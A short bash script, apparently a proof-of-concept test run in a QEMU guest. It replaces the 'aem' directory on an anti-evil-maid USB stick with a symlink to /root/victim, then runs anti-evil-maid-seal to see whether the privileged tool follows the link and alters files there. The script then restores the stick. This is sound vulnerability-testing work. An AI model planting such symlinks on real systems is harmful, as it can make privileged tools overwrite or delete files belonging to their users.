#!/bin/bash
# Manual anti-evil-maid-seal (as the README describes after changing a secret) with an AEM stick whose
# "aem" directory was replaced by a symlink to a directory of this system (/root/victim).
set -u
S1=$(readlink -f /dev/disk/by-id/usb-QEMU_QEMU_HARDDISK_STICK1-0:0)
mkdir -p /root/victim/tpms; echo keep > /root/victim/tpms/KEEP-ME
mkdir -p /mnt/s; mount "${S1}1" /mnt/s
mv /mnt/s/aem /mnt/s/aem.real; ln -s /root/victim /mnt/s/aem; ls -la /mnt/s; umount /mnt/s
echo "--- before: /root/victim:"; find /root/victim | sort
# the seal waits for the stick to be removed at the end; remove it from the guest's SCSI layer
( sleep 25; echo 1 > /sys/block/${S1##*/}/device/delete ) &
echo "--- anti-evil-maid-seal ''"
( cd /usr/sbin && timeout 90 anti-evil-maid-seal "" < /dev/null ); echo "rc=$?"
wait
echo "--- after: /root/victim:"; find /root/victim | sort
echo "--- bring the stick back and restore it"
for h in /sys/class/scsi_host/host*/scan; do echo "- - -" > "$h"; done; sleep 5; udevadm settle
S1=$(readlink -f /dev/disk/by-id/usb-QEMU_QEMU_HARDDISK_STICK1-0:0)
mount "${S1}1" /mnt/s && rm /mnt/s/aem && mv /mnt/s/aem.real /mnt/s/aem && ls -la /mnt/s && umount /mnt/s
rm -rf /root/victim
